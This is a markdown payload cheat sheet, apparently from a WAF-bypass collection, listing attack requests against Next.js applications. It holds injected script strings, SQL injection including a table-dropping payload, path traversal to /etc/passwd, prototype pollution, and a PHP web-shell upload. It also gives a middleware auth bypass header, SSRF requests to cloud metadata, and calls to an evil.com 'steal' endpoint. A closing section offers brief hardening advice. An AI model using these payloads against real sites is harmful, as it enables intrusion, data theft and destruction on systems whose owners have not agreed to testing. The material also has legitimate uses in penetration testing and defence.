---
id: WAF-TECH-004
title: Next.js WAF Bypass Payloads
category: Technology-Specific Bypasses
target_framework: Next.js
framework_versions: "12.x - 14.x (App Router & Pages Router)"
severity_range: Medium-Critical
---

# Next.js WAF Bypass Payloads

## Framework-Specific Attack Surface

Next.js characteristics affecting WAF bypass:
- **App Router (13+)** - Server Components, Server Actions, Route Handlers
- **Pages Router (legacy)** - `getServerSideProps`, `getStaticProps`, API Routes
- **Middleware** - Edge runtime, request/response manipulation
- **Image Optimization** - `/_next/image` endpoint, URL parameters
- **Static Generation** - `next export`, ISR, `revalidate`
- **Turbopack** - Development bundler differences
- **React Server Components** - Serialization boundaries

---

## 1. App Router - Server Actions

### Server Action RCE/Injection
```bash
# Server Actions are POST endpoints with specific format
# Action URL: /_next/action/[hash]

# Test Server Action injection
POST /_next/action/[action-hash]
Content-Type: application/json

{
  "actionId": "malicious-action-id",
  "args": ["<script>alert(1)</script>"],
  "state": {}
}

# Server Action with form data
POST /_next/action/[hash]
Content-Type: multipart/form-data

------WebKitFormBoundary
Content-Disposition: form-data; name="actionId"

malicious-id
------WebKitFormBoundary
Content-Disposition: form-data; name="args"

["<img src=x onerror=alert(1)>"]
```

### Server Action RCE via Props
```jsx
// If Server Action accepts user input without validation
export async function updateProfile(formData: FormData) {
  const bio = formData.get('bio');
  // Vulnerable if bio used in SQL/Shell
  await db.execute(`UPDATE users SET bio = '${bio}'`);
}

// Payload
bio: "'; DROP TABLE users; --"
bio: "'; system('id'); //"
```

---

## 2. App Router - Route Handlers (API Routes)

### Dynamic Route Parameter Injection
```bash
# App Router dynamic routes
# app/users/[id]/route.ts

# Test SQLi via dynamic param
GET /users/1' OR '1'='1
GET /users/1%20UNION%20SELECT%20*%20FROM%20users--

# Test path traversal
GET /api/files/../../etc/passwd
GET /api/files/..%2f..%2fetc%2fpasswd

# Test route segment injection
GET /users/1/../../admin
```

### Request Body Injection (POST/PUT/PATCH)
```bash
# JSON body injection
POST /api/users
Content-Type: application/json

{
  "name": "test",
  "email": "test@test.com",
  "role": "admin"  # Mass assignment
}

# Prototype pollution via JSON
{
  "name": "test",
  "__proto__": {
    "isAdmin": true
  }
}

# Constructor pollution
{
  "name": "test",
  "constructor": {
    "prototype": {
      "isAdmin": true
    }
  }
}
```

### Form Data & Multipart
```bash
# Form data with file upload
POST /api/upload
Content-Type: multipart/form-data; boundary=----WebKitFormBoundary

------WebKitFormBoundary
Content-Disposition: form-data; name="file"; filename="shell.php.jpg"
Content-Type: image/jpeg

GIF89a<?php system($_GET['cmd']); ?>
------WebKitFormBoundary
Content-Disposition: form-data; name="path"

../../../public/shell.php
------WebKitFormBoundary--
```

---

## 3. Middleware Bypasses

### Middleware Edge Runtime
```typescript
// middleware.ts runs on Edge - different WAF rules
export function middleware(request: NextRequest) {
  // Custom auth/WAF logic
  if (request.nextUrl.pathname.startsWith('/admin')) {
    // Custom validation
  }
}

// Bypass middleware
GET /admin?bypass=true
GET /admin/../admin
GET /%61%64%6d%69%6e  // URL encoded
GET /admin?middleware=bypass

// Header manipulation
x-middleware-subrequest: true
x-middleware-next: 1
```

### Middleware Rewrite/Redirect
```bash
# If middleware rewrites based on headers
GET /api/users
x-forwarded-host: evil.com
x-forwarded-proto: http

# Test middleware skip
x-nextjs-data: 1  # Next.js internal
_nextjs_traverse: true
```

---

## 4. Image Optimization Endpoint

### `/_next/image` Abuse
```bash
# Next.js Image Optimization API
# /_next/image?url=<url>&w=<width>&q=<quality>

# SSRF via image URL
GET /_next/image?url=http://169.254.169.254/latest/meta-data/&w=100&q=75
GET /_next/image?url=http://localhost:8080/admin&w=100&q=75
GET /_next/image?url=http://evil.com/steal.php?data=test&w=100&q=75

# Path traversal in URL param
GET /_next/image?url=/etc/passwd&w=100&q=75
GET /_next/image?url=file:///etc/passwd&w=100&q=75

# Open redirect via image
GET /_next/image?url=https://evil.com/redirect?next=/admin&w=100&q=75

# Large image DoS
GET /_next/image?url=https://example.com/huge-file.jpg&w=9999&q=100
```

### Image Domain Bypass
```bash
# next.config.js domains configuration
# images: { domains: ['example.com'] }

# Subdomain bypass
GET /_next/image?url=https://evil.example.com/shell.jpg&w=100

# URL encoding
GET /_next/image?url=https%3A%2F%2Fevil.com%2Fshell.jpg&w=100

# Case variation
GET /_next/image?url=HTTPS://EXAMPLE.COM/IMAGE.JPG&w=100
```

---

## 5. Static Generation / ISR Bypasses

### ISR (Incremental Static Regeneration)
```bash
# revalidate parameter manipulation
GET /blog/post-1?__nextjs_revalidate=1
GET /blog/post-1?__nextjs_revalidate=0  # Force regen
GET /blog/post-1?__nextjs_revalidate=-1  # Never expire?

# Cache poisoning via headers
GET /blog/post-1
x-forwarded-host: evil.com
host: evil.com
```

### `next export` / Static Export
```bash
# If using next export - static files served directly
# Test for XSS in static HTML
GET /blog/post-1.html
# Check for unescaped user content in static HTML
```

---

## 6. React Server Components (RSC)

### RSC Serialization Boundary
```bash
# RSC payload - test server component injection
# Server components render on server, serialize to client

# Test via form/actions
POST /_next/data/[buildid]/page.json
{
  "props": {
    "pageProps": {
      "userInput": "<script>alert(1)</script>"
    }
  }
}

# RSC stream injection
# If using streaming
```

### Server Component Props Injection
```tsx
// Server Component
async function Page({ params }: { params: { id: string } }) {
  const data = await db.query(`SELECT * FROM users WHERE id = ${params.id}`);
  return <div>{data.name}</div>;
}

// Test SQLi via params
GET /users/1' OR '1'='1
```

---

## 7. Pages Router (Legacy) - API Routes

### `/pages/api/` Routes
```bash
# Same as App Router Route Handlers
# /pages/api/users.ts

# SQLi
GET /api/users?id=1' OR '1'='1

# NoSQL injection (if using MongoDB)
POST /api/users
{"email": {"$ne": null}, "password": {"$ne": null}}

# Prototype pollution
POST /api/users
{"__proto__": {"isAdmin": true}}

# File upload
POST /api/upload
multipart/form-data with shell.php.jpg
```

### `getServerSideProps` / `getStaticProps`
```bash
# Test data fetching injection
# getServerSideProps runs on each request

# Context injection
GET /blog/post-1?slug=1' OR '1'='1

# Preview mode bypass
GET /blog/post-1?__nextjs_preview_mode=1
GET /blog/post-1?__nextjs_preview_data=eyJ...
```

---

## 8. WAF-Specific Next.js Bypasses

### Cloudflare
```bash
# Cloudflare caches Next.js static assets
# Test cache poisoning
GET /_next/static/chunks/main.js
Host: evil.com

# Cloudflare may not inspect /_next/ paths
```

### ModSecurity (CRS)
```bash
# CRS rules may miss Next.js specific paths
# Test /_next/ paths
GET /_next/data/[buildid]/page.json
GET /_next/image?url=...

# Test App Router action endpoints
POST /_next/action/[hash]
```

### AWS WAF
```bash
# AWS WAF may not parse multipart in Server Actions
# Test multipart/form-data in Server Actions
```

---

## 9. Verification Checklist

| Test | Payload | Expected Bypass |
|------|---------|-----------------|
| Server Action | JSON with XSS in args | Stored XSS |
| Route Handler | `id=1' OR '1'='1` | SQLi |
| Image Endpoint | `url=http://169.254.169.254/` | SSRF |
| Middleware | `x-middleware-subrequest: true` | Auth bypass |
| Prototype Pollution | `__proto__.isAdmin=true` | Privilege escalation |
| ISR | `__nextjs_revalidate=0` | Cache poisoning |
| Image Domain | `evil.example.com` | Domain bypass |

---

## 10. Configuration Hardening (Defense)

```javascript
// next.config.js
module.exports = {
  // Disable powered by header
  poweredByHeader: false,
  
  // Strict image domains
  images: {
    domains: ['trusted-cdn.com'],  // No wildcards
    remotePatterns: [
      { protocol: 'https', hostname: 'trusted-cdn.com' }
    ],
    dangerouslyAllowSVG: false,
    contentSecurityPolicy: "default-src 'self'; script-src 'self';",
  },
  
  // Strict headers
  async headers() {
    return [
      {
        source: '/:path*',
        headers: [
          { key: 'X-DNS-Prefetch-Control', value: 'on' },
          { key: 'X-Content-Type-Options', value: 'nosniff' },
          { key: 'X-Frame-Options', value: 'SAMEORIGIN' },
          { key: 'X-XSS-Protection', value: '1; mode=block' },
          { key: 'Referrer-Policy', value: 'strict-origin-when-cross-origin' },
          { key: 'Permissions-Policy', value: 'camera=(), microphone=(), geolocation=()' },
        ],
      },
    ];
  },
  
  // Disable x-powered-by
  // Configure strict CSP
  
  // Experimental: strict route matching
  // experimental: { strictNextHead: true }
};

// Middleware security
// middleware.ts
export function middleware(request: NextRequest) {
  // Rate limiting
  // Auth validation
  // Input sanitization
  // Block suspicious paths
  if (request.nextUrl.pathname.includes('..') || 
      request.nextUrl.pathname.includes('%2e%2e')) {
    return new NextResponse('Forbidden', { status: 403 });
  }
}
```

```typescript
// lib/security.ts - Input sanitization
export function sanitizeInput(input: string): string {
  return input
    .replace(/[<>\"'&]/g, '')
    .replace(/javascript:/gi, '')
    .replace(/on\w+=/gi, '')
    .trim();
}

export function validateId(id: string): boolean {
  return /^[a-zA-Z0-9_-]+$/.test(id);
}
```
